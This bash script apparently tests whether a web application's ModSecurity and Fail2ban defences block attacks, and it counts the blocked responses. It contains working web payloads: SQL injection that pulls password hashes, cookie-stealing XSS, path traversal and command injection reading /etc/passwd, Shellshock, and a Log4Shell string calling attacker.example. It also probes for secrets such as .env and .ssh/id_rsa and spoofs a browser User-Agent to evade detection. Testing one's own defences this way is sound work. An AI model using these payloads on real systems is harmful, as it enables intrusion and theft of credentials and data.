#!/bin/bash
# Attack 3 - Web application attacks: content discovery and injection.
#
# Logic: with the login closed, an attacker looks for (3a) forgotten files and
# admin pages (.git, .env, backups, /admin, server-status) with a content
# scanner, and (3b) injection flaws: SQL injection (the app sits on the ORG-DB),
# XSS, path traversal / LFI, OS command injection, Log4Shell, Shellshock, sent
# with a browser User-Agent so they are not stopped just for the tool name.
# (3c) sqlmap, if installed, automates the SQL injection on the login form.
# What is measured: the answer to each payload, and when Fail2ban (jail
# cc-nginx-modsecurity, 5 blocked requests in 10 min) cuts the attacker off.
#
#   TARGET=<fw WAN> infra/attacks/30-web-scan.sh
. "$(dirname "$0")/lib.sh"
banner "Attack 3 - content discovery and injection against the web application"
UA='Mozilla/5.0 (Macintosh; Intel Mac OS X 14_0) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/17.0 Safari/605.1.15'
wait_unbanned "before the attack" || exit 1

title "3a. Content discovery (gobuster)"
cat > $WORK/paths.txt <<'EOF'
admin
login
.git/HEAD
.env
config.json
backup.zip
db.sql
server-status
phpmyadmin
wp-login.php
api
status
health
healthz
debug
console
.ssh/id_rsa
package.json
node_modules
static
EOF
if have gobuster; then
  timeout 120 gobuster dir -q -k -u "https://$TARGET:$HTTPS_PORT" -H "Host: $WWW" -w $WORK/paths.txt -t 4 --timeout 5s \
    -s 200,204,301,302,303,307,401,403,404,429 -b '' --no-error 2>&1 | head -30
  echo "(Status 403 = ModSecurity: gobuster is a known scanner User-Agent)"
else note "gobuster not installed"; fi
tcp_open "$HTTPS_PORT" || blocked "gobuster: banned by Fail2ban (cc-nginx-modsecurity) during the scan"
wait_unbanned "after gobuster" || exit 1
# The same paths as a browser would ask for them: what is actually there?
step "The same paths with a browser User-Agent"
found=""
while read -r p; do
  r=$(web -A "$UA" -o /dev/null -w '%{http_code}' "https://$WWW/$p")
  printf '  %-16s %s\n' "/$p" "$r"
  [ "$r" = 200 ] && found="$found /$p"
  [ "$r" = 000 ] && { note "no answer: banned"; break; }
done < $WORK/paths.txt
if [ "$found" = " /login" ]; then blocked "nothing exposed besides the login page (no .git, .env, backups, admin consoles; /health is internal only)"
else note "200 for:$found"; fi

wait_unbanned "after 3a" || exit 1

title "3b. Injection payloads (browser User-Agent)"
inj() {  # inj NAME CURL-ARGS...
  local name=$1; shift
  local r; r=$(web -A "$UA" -o /dev/null -w '%{http_code}' "$@")
  printf '  %-36s HTTP %s\n' "$name" "$r"
  echo "$r" >> $WORK/codes
}
: > $WORK/codes
inj "SQLi tautology (query)"        "https://$WWW/login?id=1'%20OR%20'1'='1"
inj "SQLi UNION (query)"            "https://$WWW/?q=1%20UNION%20SELECT%20username,password_hash%20FROM%20users--"
inj "SQLi time-based (pg_sleep)"    "https://$WWW/?q=1;SELECT%20pg_sleep(5)--"
csrf=$(web -c $WORK/j -b $WORK/j -A "$UA" "https://$WWW/login" | grep -o 'name="csrf" value="[^"]*"' | cut -d'"' -f4)
inj "SQLi in the login username"    -c $WORK/j -b $WORK/j --data-urlencode "csrf=$csrf" --data-urlencode "username=admin'--" \
                                    --data-urlencode "password=x" --data-urlencode "totp=000000" "https://$WWW/login"
inj "XSS reflected"                 "https://$WWW/login?next=<script>alert(document.cookie)</script>"
inj "XSS event handler"             "https://$WWW/?q=%3Cimg%20src=x%20onerror=alert(1)%3E"
inj "Path traversal"                --path-as-is "https://$WWW/static/../../../../etc/passwd"
inj "LFI encoded"                   "https://$WWW/?file=..%2f..%2f..%2fetc%2fpasswd"
inj "OS command injection"          "https://$WWW/?host=127.0.0.1;cat%20/etc/passwd"
inj "Log4Shell (JNDI) in a header"  -H 'X-Api-Version: ${jndi:ldap://attacker.example/a}' "https://$WWW/login"
inj "Shellshock in User-Agent"      -A '() { :; }; /bin/cat /etc/passwd' "https://$WWW/login"
inj "Normal request (control)"      "https://$WWW/login"
c403=$(grep -c '^403$' $WORK/codes); c000=$(grep -c '^000$' $WORK/codes)
echo "blocked 403: $c403   no answer: $c000   of $(wc -l < $WORK/codes | tr -d ' ')"
[ "$c000" -gt 0 ] && blocked "ModSecurity blocked the payloads (403) and Fail2ban (cc-nginx-modsecurity) banned the attacker after 5: the rest got no answer" \
  || { [ "$c403" -ge 10 ] && blocked "ModSecurity blocked the payloads (403)" || note "some payloads were not blocked: see the list"; }

wait_unbanned "after 3b" || exit 1

title "3c. sqlmap on the login form"
if have sqlmap; then
  timeout 180 sqlmap -u "https://$TARGET:$HTTPS_PORT/login" --headers="Host: $WWW" --random-agent \
    --data="csrf=x&username=admin&password=x&totp=000000" -p username --batch --level 2 --risk 1 \
    --flush-session --disable-coloring 2>&1 | grep -E 'WAF|IPS|403|not injectable|injectable|connection|CRITICAL|WARNING' | head -20
  tcp_open "$HTTPS_PORT" && note "still reachable after sqlmap" || blocked "sqlmap: detected as WAF-protected and banned"
else
  note "sqlmap not installed (brew install sqlmap): skipped"
fi
